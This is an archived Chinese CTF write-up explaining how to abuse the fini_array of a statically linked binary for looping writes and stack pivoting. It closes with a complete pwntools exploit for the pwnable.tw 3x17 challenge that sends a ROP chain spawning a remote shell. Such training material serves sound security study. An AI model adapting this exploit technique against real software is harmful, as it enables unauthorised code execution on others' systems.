---
title: 静态pwn
author: abf1ag
blog_name: ABf1ag's blog
blog_url: https://abf1ag.github.io/
source_url: https://abf1ag.github.io/2021/07/14/jing-tai-pwn
published_at: '2021-07-14'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags: []
summary: 第一次遇到一个静态堆题，一开始鸹貔了，把他当动态的来做了，写到泄露libc基址的时候发现不对劲了😨 对于这个题，我们可以使用finiarray来进行栈迁移。 先看看start函数,将fini、init、main都放入寄存器中作为参数。
  finiarray 可以发现是先调用finiarray[1]，在调用finiarra...
license: 版权归原作者所有
content_hash: sha256:68dbb4373fa96d0f4c42592e0101e0a6ab032fe72a7b8ad4e50c8c13899189a9
---

> **原文标题**：静态pwn
> **作者 / 博客**：abf1ag（[ABf1ag's blog](https://abf1ag.github.io/)）
> **原文链接**：<https://abf1ag.github.io/2021/07/14/jing-tai-pwn>
> **发布日期**：2021-07-14 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 静态pwn

第一次遇到一个静态堆题，一开始鸹貔了，把他当动态的来做了，写到泄露libc基址的时候发现不对劲了😨

对于这个题，我们可以使用fini_array来进行栈迁移。

先看看_start函数,将fini、init、main都放入寄存器中作为参数。

```
.text:0000000000401A60                 public start
.text:0000000000401A60 start           proc near               ; DATA XREF: LOAD:0000000000400018↑o
.text:0000000000401A60 ; __unwind {
.text:0000000000401A60                 xor     ebp, ebp
.text:0000000000401A62                 mov     r9, rdx
.text:0000000000401A65                 pop     rsi
.text:0000000000401A66                 mov     rdx, rsp
.text:0000000000401A69                 and     rsp, 0FFFFFFFFFFFFFFF0h
.text:0000000000401A6D                 push    rax
.text:0000000000401A6E                 push    rsp
// 以此将 fini、init、main 地址压入寄存器
.text:0000000000401A6F                 mov     r8, offset sub_402BD0; fini
.text:0000000000401A76                 mov     rcx, offset loc_402B40;init
.text:0000000000401A7D                 mov     rdi, offset main
.text:0000000000401A84                 db      67h
.text:0000000000401A84                 call    __libc_start_main
.text:0000000000401A8A                 hlt
.text:0000000000401A8A ; } // starts at 401A60
.text:0000000000401A8A start           endp
```

**fini_array**

可以发现是先调用fini_array[1]，在调用fini_array[0],因此如果将`__libc_csu_fini`函数地址填入fini_array[0]中即可无限循环调用fini_array。如果将fini_array[0]填入leave_ret地址，即可进行栈迁移。

```
.fini_array:00000000004B40F0 _fini_array     segment para public 'DATA' use64
.fini_array:00000000004B40F0                 assume cs:_fini_array
.fini_array:00000000004B40F0                 ;org 4B40F0h
.fini_array:00000000004B40F0 _fini_array_0   dq offset sub_401B00    ; DATA XREF: .text:000000000040291C↑o
.fini_array:00000000004B40F0                                         ; __libc_csu_fini+8↑o
.fini_array:00000000004B40F8                 dq offset sub_401580
.fini_array:00000000004B40F8 _fini_array     ends
```

```
.text:0000000000402960 __libc_csu_fini proc near               ; DATA XREF: start+F↑o
.text:0000000000402960 ; __unwind {
.text:0000000000402960                 push    rbp
.text:0000000000402961                 lea     rax, unk_4B4100
.text:0000000000402968                 lea     rbp, _fini_array_0;改变ebp值
.text:000000000040296F                 push    rbx
.text:0000000000402970                 sub     rax, rbp
.text:0000000000402973                 sub     rsp, 8
.text:0000000000402977                 sar     rax, 3
.text:000000000040297B                 jz      short loc_402996
.text:000000000040297D                 lea     rbx, [rax-1]
.text:0000000000402981                 nop     dword ptr [rax+00000000h]
.text:0000000000402988
.text:0000000000402988 loc_402988:                             ; CODE XREF: __libc_csu_fini+34↓j
.text:0000000000402988                 call    qword ptr [rbp+rbx*8+0]
.text:000000000040298C                 sub     rbx, 1
.text:0000000000402990                 cmp     rbx, 0FFFFFFFFFFFFFFFFh
.text:0000000000402994                 jnz     short loc_402988
.text:0000000000402996
.text:0000000000402996 loc_402996:                             ; CODE XREF: __libc_csu_fini+1B↑j
.text:0000000000402996                 add     rsp, 8
.text:000000000040299A                 pop     rbx
.text:000000000040299B                 pop     rbp
.text:000000000040299C                 jmp     sub_48E32C
.text:000000000040299C ; } // starts at 402960
.text:000000000040299C __libc_csu_fini endp
```

**可以通过找到hook的地址，然后写入shellcode，开启了NX保护的话，需要使用mprotect将段给予权限。**

![image-20210714123009279](https://le1a-1308465514.cos.ap-shanghai.myqcloud.com/2023/02/07/b22b86c80dbfe.png)

### 例题：pwnable.tw 3x17

经测试`sub_40ee70`函数是将你输入的值转为16进制地址。因此我们就可以进行任意地址读写操作。

![image-20210922224507213](https://le1a-1308465514.cos.ap-shanghai.myqcloud.com/2023/02/07/e4162ece2fbf0.png)

由于是静态pwn，也没有system函数和/bin/sh字符串，因此我们想到利用fini_array进行无限写的操作。只需要将fini_array[1]覆盖为main函数地址（**如果直接跳转到main函数中间，那么就会因为有canary而报错。并且byte_4b9330他是unsigned int8,因此美循环0x100次就会变回1，今儿继续任意读写地址**），将fini_array[0]覆盖为__libc_csu_fini函数的地址就可以进行无限写。接着我们只需要将rop写到fini_array[0]+0x10的位置上，然后再覆盖fini_array[0]为leave|ret,fini_array[1]覆盖为ret的地址就能将栈迁移到目标位置执行rop。

exp：

```
#适当添加sleep函数才能打通，当网络不太好的时候
from pwn import *
#io=process('./3x17')
io=remote('chall.pwnable.tw' ,10105)
context.log_level='debug'
pop_rdi=0x0000000000401696
pop_rdx_rsi=0x000000000044a309
pop_rax=0x000000000041e4af
syscall=0x00000000004022b4
leaver=0x0000000000401C4B

io.sendlineafter('addr:','4931824')
io.sendlineafter('data:',p64(0x402960)+p64(0x401B6D))
sleep(0.5)
io.sendlineafter('addr:','4931840')
io.sendlineafter('data:',p64(pop_rdi)+p64(0x4B4140)+p64(pop_rdx_rsi))
sleep(0.5)
io.sendlineafter('addr:','4931864')
io.sendlineafter('data:',p64(0)+p64(0)+p64(pop_rax))
sleep(0.5)
io.sendlineafter('addr:','4931888')
io.sendlineafter('data:',p64(59)+p64(syscall)+'/bin/sh\x00')
sleep(0.5)
io.sendlineafter('addr:','4931824')
#gdb.attach(io,'b *0x402960')
io.sendafter('data:',p64(leaver)+p64(leaver+1)+p64(pop_rdi))
io.recv(0x14+0xa)
io.interactive()
```
